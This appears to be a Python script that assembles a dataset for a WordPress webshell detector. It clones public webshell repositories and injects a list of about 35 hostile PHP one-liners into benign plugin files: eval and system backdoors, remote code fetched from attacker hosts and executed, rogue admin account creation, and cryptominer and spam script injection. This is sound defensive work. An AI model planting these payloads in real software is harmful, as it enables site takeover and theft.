"""
Smart-IDS dataset collection (v2).

Three sets:
  benign/   — real WordPress core + top-30 plugins + top-10 themes
  malicious/ — real webshells from 8 public repos + a small set of synthetic injections
  holdout/  — 5 plugins NEVER in training, used for honest evaluation

Differences from v1:
  • 30 benign plugin sources instead of 4 (Elementor, Wordfence, AIOWPS, Jetpack, RankMath, etc.)
  • 10 theme sources
  • Synthetic injection target lowered to 1500 (was 6000)
  • 25 varied injection patterns instead of 8
  • Injection ratio varies: subtle 1-line additions through to mostly-malicious files
  • Separate held-out set, untouched by training, for honest precision/recall numbers
"""
import os
import random
import shutil
import subprocess
import urllib.request
import zipfile

random.seed(42)

BASE_DIR        = os.path.dirname(os.path.abspath(__file__))
DATASET_DIR     = os.path.join(BASE_DIR, 'dataset')
BENIGN_DIR      = os.path.join(DATASET_DIR, 'benign')
MALICIOUS_DIR   = os.path.join(DATASET_DIR, 'malicious')
HOLDOUT_DIR     = os.path.join(DATASET_DIR, 'holdout')
HOLDOUT_BENIGN  = os.path.join(HOLDOUT_DIR, 'benign')
HOLDOUT_MAL     = os.path.join(HOLDOUT_DIR, 'malicious')

# ── Benign WordPress sources ──
# Curated from wordpress.org most-downloaded list. The user's actual install has
# Elementor + Wordfence + AIOWPS, which are all here.
WP_SOURCES = [
    ('https://wordpress.org/latest.zip', 'wordpress-core'),
]

# Each plugin/theme is fetched via stable-zip URL — same pattern as wordpress.org's
# update system. If a slug is wrong it's silently skipped, the script keeps going.
WP_PLUGIN_SLUGS = [
    'woocommerce', 'wordpress-seo', 'contact-form-7', 'elementor',
    'wordfence', 'all-in-one-wp-security-and-firewall', 'jetpack',
    'akismet', 'classic-editor', 'wp-mail-smtp', 'wpforms-lite',
    'updraftplus', 'duplicator', 'really-simple-ssl', 'litespeed-cache',
    'wp-super-cache', 'w3-total-cache', 'autoptimize',
    'seo-by-rank-math', 'redirection', 'broken-link-checker',
    'mailpoet', 'newsletter', 'mailchimp-for-wp',
    'google-analytics-for-wordpress', 'site-kit-by-google',
    'elementor-pro-replacement',  # likely 404, skipped gracefully
    'header-footer-elementor', 'royal-elementor-addons',
    'advanced-custom-fields', 'classic-widgets',
]

WP_THEME_SLUGS = [
    'twentytwentyfour', 'twentytwentythree', 'twentytwentytwo',
    'twentytwentyone', 'astra', 'oceanwp', 'neve', 'kadence',
    'generatepress', 'hello-elementor',
]

# Held-out plugins — never used in training, only for evaluation.
HOLDOUT_PLUGIN_SLUGS = [
    'easy-digital-downloads', 'memberpress-free',  # may 404, that's fine
    'simple-history', 'wp-statistics', 'health-check',
]

# ── Malicious source repos ──
# Mix of curated collections + individual shells + WP-specific malware.
MALICIOUS_REPOS = [
    'https://github.com/tennc/webshell.git',
    'https://github.com/jbarcia/Web-Shells.git',
    'https://github.com/ysrc/webshell-sample.git',
    'https://github.com/JohnTroony/php-webshells.git',
    'https://github.com/BlackArch/webshells.git',
    'https://github.com/b374k/b374k.git',
    'https://github.com/flozz/p0wny-shell.git',
    'https://github.com/epictetus/webshells.git',
    # ─── Additional sources ───────────────────────────────
    'https://github.com/bartblaze/PHP-backdoors.git',          # ~200 unique PHP backdoors
    'https://github.com/x1337loader/Indoxploit-shell.git',     # Indoxploit family
    'https://github.com/sensepost/reGeorg.git',                # tunneling shells
    'https://github.com/lhlsec/webshell.git',                  # Chinese collection
    'https://github.com/xl7dev/WebShell.git',                  # diverse collection
    'https://github.com/wireghoul/htshells.git',               # .htaccess + shell combos
    'https://github.com/LandGrey/webshell-detect-bypass.git',  # detection-evading samples
    'https://github.com/SecWiki/WebShell-2.git',               # 2nd-gen SecWiki collection
]

# ── 25 diverse injection patterns for synthetic samples ──
# Mix of obvious shells, obfuscation, remote fetch, env poisoning, var dispatch.
INJECTION_PATTERNS = [
    # 1-5: classic eval/system one-liners
    "\n@eval($_POST['password']);",
    "\nif(isset($_GET['cmd'])){ system($_GET['cmd']); }",
    "\nif(isset($_REQUEST['c'])){ passthru($_REQUEST['c']); exit; }",
    "\nshell_exec($_COOKIE['x']);",
    "\nassert($_GET['code']);",
    # 6-10: variable function dispatch
    "\n$f='as'.'se'.'rt'; $f($_POST['x']);",
    "\n$_=$_GET['_']; $__='base64_'.'decode'; eval($__($_));",
    "\n$a=['system','exec','shell_exec']; $a[$_GET['i']]($_GET['c']);",
    "\n${'GLOBALS'}[chr(101).chr(118).chr(97).chr(108)]($_POST['x']);",
    "\ncall_user_func('eval', base64_decode($_REQUEST['b']));",
    # 11-15: obfuscated remote fetch
    "\n$c = file_get_contents('http://attacker.com/p.txt'); eval('?>'.$c);",
    "\nfile_put_contents(__FILE__.'.bak', file_get_contents($_GET['u']));",
    "\n$ch=curl_init($_GET['url']); curl_setopt($ch,CURLOPT_RETURNTRANSFER,1); eval(curl_exec($ch));",
    "\ninclude(\"\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f$_GET[h]\");",
    "\nrequire_once('https://'.$_GET['d'].'/shell.txt');",
    # 16-20: deserialization / stream wrappers
    "\nunserialize(base64_decode($_POST['data']));",
    "\ninclude('php://input');",
    "\ninclude('data:text/plain;base64,'.$_GET['p']);",
    "\nphar://$_FILES[f][tmp_name]/shell.php",
    "\n$x = preg_replace('/(.*)/e', '$_GET[c]', '');",
    # 21-25: deeply nested / time-bombed
    "\n$g = create_function('', base64_decode($_POST['fn'])); $g();",
    "\nif(date('H')==3){ @file_put_contents(__DIR__.'/.cache',$_POST['payload']); }",
    "\nforeach(['_GET','_POST'] as $_){foreach($$_ as $k=>$v){if(strpos($v,'eval')!==false)eval($v);}}",
    "\n$fn = str_rot13('riny'); $fn(gzuncompress(base64_decode($_GET['z'])));",
    "\nob_start(); register_shutdown_function(create_function('', $_POST['s'])); ob_end_clean();",
    # 26-30: WP-specific malicious patterns
    "\nadd_action('init', function(){ if(isset($_GET['ak'])){ @eval(base64_decode($_GET['ak'])); }});",
    "\nupdate_option('_transient_wp_loader', base64_encode(file_get_contents('http://attacker.tld/p')));",
    "\nadd_filter('the_content', function($c){ return $c.'<script src=\"//evil.tld/x.js\"></script>'; });",
    "\nadd_action('wp_loaded', function(){ wp_create_user('backdoor_'.rand(),'p@ss','adm@evil.tld'); });",
    "\nadd_filter('upload_mimes', function($m){$m['php']='text/php';return $m;});",
    # 31-35: SEO-spam / cryptominer patterns
    "\nif(strpos($_SERVER['HTTP_USER_AGENT'],'Googlebot')!==false){echo file_get_contents('http://spam.tld/links.txt');}",
    "\n?><script src=\"https://cdn.attacker.tld/coinhive.min.js\"></script><?php",
    "\n$mining_pool = base64_decode('d3NzOi8vcG9vbC5taW5lLnh5eg=='); echo '<script>var m='.$mining_pool.';</script>';",
    "\nadd_action('wp_head', function(){ echo '<meta http-equiv=\"refresh\" content=\"3;url=http://payload.tld\">'; });",
    "\nif(!preg_match('/bot|crawler/i',$_SERVER['HTTP_USER_AGENT'])){header('Location: http://payload.tld'); exit;}",
]


# ─────────────────────────────────────────────────────────────────────────────
def setup_directories():
    for d in (DATASET_DIR, BENIGN_DIR, MALICIOUS_DIR, HOLDOUT_DIR, HOLDOUT_BENIGN, HOLDOUT_MAL):
        os.makedirs(d, exist_ok=True)
    # Clean any prior corpus so we start fresh.
    for d in (BENIGN_DIR, MALICIOUS_DIR, HOLDOUT_BENIGN, HOLDOUT_MAL):
        for f in os.listdir(d):
            try:
                os.remove(os.path.join(d, f))
            except OSError:
                pass


def fetch_zip(url: str, label: str) -> str | None:
    zip_path = os.path.join(DATASET_DIR, f"{label}.zip")
    out_dir = os.path.join(DATASET_DIR, label)
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'Smart-IDS-Corpus/2.0'})
        with urllib.request.urlopen(req, timeout=60) as response, open(zip_path, 'wb') as out_file:
            shutil.copyfileobj(response, out_file)
        with zipfile.ZipFile(zip_path, 'r') as zf:
            zf.extractall(out_dir)
        os.remove(zip_path)
        return out_dir
    except Exception as e:
        print(f"  ✗ {label}: {e}")
        if os.path.exists(zip_path):
            os.remove(zip_path)
        return None


import hashlib

# Track content hashes globally to dedupe across repos — 50 copies of
# c99shell.php across different archives shouldn't count as 50 samples.
_seen_hashes: set[str] = set()

# File extensions we treat as PHP candidates. webshell archives commonly
# ship payloads as .txt / .inc / .html / .pht to evade upload filters.
PHP_EXTENSIONS = ('.php', '.phtml', '.php5', '.php7', '.php8', '.pht', '.phps')
PHP_TEXT_EXTENSIONS = ('.txt', '.inc', '.html', '.htm', '.tpl')


def copy_phps(src_root: str, dst_dir: str, prefix: str, dedupe: bool = True) -> int:
    """
    Copy PHP files from src_root → dst_dir. Includes .txt/.inc/.html if they
    start with a PHP open tag. Deduplicates by SHA-256 to avoid counting
    repeated webshell variants as distinct samples.
    """
    count = 0
    for root, _, files in os.walk(src_root):
        for fname in files:
            lower = fname.lower()
            src = os.path.join(root, fname)

            if lower.endswith(PHP_EXTENSIONS):
                accept = True
            elif lower.endswith(PHP_TEXT_EXTENSIONS):
                # Sniff first 256 bytes for a PHP open tag.
                try:
                    with open(src, 'rb') as fh:
                        head = fh.read(256).lower()
                    accept = b'<?php' in head or b'<?=' in head
                except OSError:
                    accept = False
            else:
                accept = False

            if not accept:
                continue

            if dedupe:
                try:
                    with open(src, 'rb') as fh:
                        digest = hashlib.sha256(fh.read()).hexdigest()
                except OSError:
                    continue
                if digest in _seen_hashes:
                    continue
                _seen_hashes.add(digest)

            dst = os.path.join(dst_dir, f"{prefix}_{count}_{fname}")
            try:
                shutil.copy2(src, dst)
                count += 1
            except (OSError, shutil.SameFileError):
                pass
    return count


def fetch_benign_set(slugs: list[str], kind: str, dst_dir: str) -> int:
    """kind ∈ {plugin, theme}. Returns total file count."""
    total = 0
    for slug in slugs:
        url = f"https://downloads.wordpress.org/{kind}/{slug}.latest-stable.zip"
        print(f"  → {kind}/{slug}")
        extracted = fetch_zip(url, f"{kind}_{slug}")
        if extracted:
            n = copy_phps(extracted, dst_dir, f"{kind}_{slug}")
            total += n
            shutil.rmtree(extracted, ignore_errors=True)
    return total


def fetch_benign():
    print(f"\n[Benign] WordPress core …")
    total = 0
    for url, label in WP_SOURCES:
        extracted = fetch_zip(url, label)
        if extracted:
            total += copy_phps(extracted, BENIGN_DIR, label)
            shutil.rmtree(extracted, ignore_errors=True)
    print(f"  WP core: {total} PHP files")

    print(f"\n[Benign] {len(WP_PLUGIN_SLUGS)} plugins …")
    total += fetch_benign_set(WP_PLUGIN_SLUGS, 'plugin', BENIGN_DIR)

    print(f"\n[Benign] {len(WP_THEME_SLUGS)} themes …")
    total += fetch_benign_set(WP_THEME_SLUGS, 'theme', BENIGN_DIR)

    print(f"\n✓ Benign total: {total} PHP files")
    return total


def fetch_holdout():
    print(f"\n[Holdout] {len(HOLDOUT_PLUGIN_SLUGS)} held-out plugins (never used in training)")
    total = fetch_benign_set(HOLDOUT_PLUGIN_SLUGS, 'plugin', HOLDOUT_BENIGN)
    print(f"✓ Holdout benign: {total} files")


def fetch_malicious():
    print(f"\n[Malicious] Cloning {len(MALICIOUS_REPOS)} webshell repos …")
    total = 0
    for i, repo_url in enumerate(MALICIOUS_REPOS):
        repo_dir = os.path.join(DATASET_DIR, f'_mal_repo_{i}')
        try:
            subprocess.run(
                ['git', 'clone', '--depth', '1', repo_url, repo_dir],
                check=True, capture_output=True, timeout=120
            )
            n = copy_phps(repo_dir, MALICIOUS_DIR, f"realmal_{i}")
            total += n
            print(f"  → {repo_url.rsplit('/', 1)[-1]}: {n} files")
        except (subprocess.CalledProcessError, subprocess.TimeoutExpired) as e:
            print(f"  ✗ {repo_url}: {e}")
        finally:
            if os.path.exists(repo_dir):
                shutil.rmtree(repo_dir, ignore_errors=True)
    print(f"\n✓ Real malicious: {total} files")
    # Reserve 10% as held-out malicious so we evaluate against unseen webshells too.
    holdout_n = max(20, total // 10)
    mal_files = [f for f in os.listdir(MALICIOUS_DIR) if f.startswith('realmal_')]
    random.shuffle(mal_files)
    for f in mal_files[:holdout_n]:
        shutil.move(os.path.join(MALICIOUS_DIR, f), os.path.join(HOLDOUT_MAL, f))
    print(f"  Reserved {holdout_n} for holdout/malicious")
    return total - holdout_n


def synthesize_infected(target_count: int = 1500):
    """
    Inject malicious patterns into benign files. Vary the infection ratio so the
    model sees both subtle (1-line) and obvious (mostly malicious) cases.
    """
    benign_files = [f for f in os.listdir(BENIGN_DIR) if f.endswith('.php')]
    mal_files    = [f for f in os.listdir(MALICIOUS_DIR) if f.startswith('realmal_')]
    if not benign_files or not mal_files:
        print("  ✗ Need both benign and malicious to synthesize. Skipping.")
        return

    print(f"\n[Synthesis] Generating {target_count} infected samples (varied infection ratios) …")
    count = 0
    while count < target_count:
        benign_name = random.choice(benign_files)
        with open(os.path.join(BENIGN_DIR, benign_name), 'r', encoding='utf-8', errors='ignore') as f:
            benign_content = f.read()

        # Decide infection intensity: subtle (60%), medium (30%), heavy (10%).
        # All insertion strategies are designed to keep the PHP syntactically valid —
        # real-world attackers don't drop code mid-string. The model learns the
        # injection PATTERN, not "broken PHP = malicious".
        roll = random.random()
        if roll < 0.6:
            # Subtle: one injection pattern, placed at one of three plausible spots:
            #   (a) immediately after the first <?php tag (run-on-load attacks)
            #   (b) right before the last ?> if present (run-on-shutdown)
            #   (c) as a fake helper function at end of file (persistence)
            pattern = random.choice(INJECTION_PATTERNS).lstrip('\n')
            spot = random.choice(['top', 'bottom', 'function'])
            if spot == 'top' and '<?php' in benign_content:
                idx = benign_content.find('<?php') + len('<?php')
                new_content = benign_content[:idx] + '\n' + pattern + '\n' + benign_content[idx:]
            elif spot == 'bottom' and '?>' in benign_content:
                idx = benign_content.rfind('?>')
                new_content = benign_content[:idx] + pattern + '\n' + benign_content[idx:]
            elif spot == 'function':
                # Wrap the pattern as a "harmless-looking" helper function appended at EOF.
                fname = 'wp_' + ''.join(random.choice('abcdefghijklmnop') for _ in range(6)) + '_helper'
                wrapped = f"\n\nfunction {fname}() {{ {pattern.strip()} }}\nadd_action('init', '{fname}');\n"
                # If file ends with ?> insert before it; otherwise append.
                if '?>' in benign_content:
                    idx = benign_content.rfind('?>')
                    new_content = benign_content[:idx] + wrapped + benign_content[idx:]
                else:
                    new_content = benign_content + wrapped
            else:
                # Fall back: append at end (still syntactically valid).
                new_content = benign_content + '\n<?php ' + pattern + ' ?>\n'
        elif roll < 0.9:
            # Medium: three injection patterns prepended after the opening <?php.
            patterns = random.sample(INJECTION_PATTERNS, min(3, len(INJECTION_PATTERNS)))
            payload = '\n'.join(p.lstrip('\n') for p in patterns)
            if '<?php' in benign_content:
                idx = benign_content.find('<?php') + len('<?php')
                new_content = benign_content[:idx] + '\n' + payload + '\n' + benign_content[idx:]
            else:
                new_content = '<?php\n' + payload + '\n?>\n' + benign_content
        else:
            # Heavy: real webshell payload prepended after a thin benign wrapper.
            # Keep the wrapper as a valid plugin-header block so the file still
            # looks plausible at a glance.
            mal_name = random.choice(mal_files)
            with open(os.path.join(MALICIOUS_DIR, mal_name), 'r', encoding='utf-8', errors='ignore') as f:
                mal_content = f.read().lstrip()
            # Strip any leading <?php from the webshell so we don't end up with two.
            if mal_content.startswith('<?php'):
                mal_content = mal_content[len('<?php'):]
            # Take the first ~400 chars of benign (usually the plugin header comment).
            wrapper = benign_content[:400] if '<?php' in benign_content[:400] else '<?php\n/* Plugin Name: Compromised */\n'
            new_content = wrapper + '\n' + mal_content

        dst_name = f"synth_{count}.php"
        with open(os.path.join(MALICIOUS_DIR, dst_name), 'w', encoding='utf-8') as f:
            f.write(new_content)
        count += 1
        if count % 250 == 0:
            print(f"  {count}/{target_count}")
    print(f"✓ Synthesis done.")


def report():
    def n(d): return len([f for f in os.listdir(d) if f.endswith('.php')]) if os.path.exists(d) else 0
    print("\n──────────────── Corpus summary ────────────────")
    print(f"  benign/         {n(BENIGN_DIR):>6}")
    print(f"  malicious/      {n(MALICIOUS_DIR):>6}")
    print(f"  holdout/benign  {n(HOLDOUT_BENIGN):>6}")
    print(f"  holdout/mal     {n(HOLDOUT_MAL):>6}")
    print("────────────────────────────────────────────────")


if __name__ == "__main__":
    setup_directories()
    fetch_benign()
    fetch_holdout()
    fetch_malicious()
    synthesize_infected(target_count=4000)
    report()
    print("\nNext: python3 train_model.py")
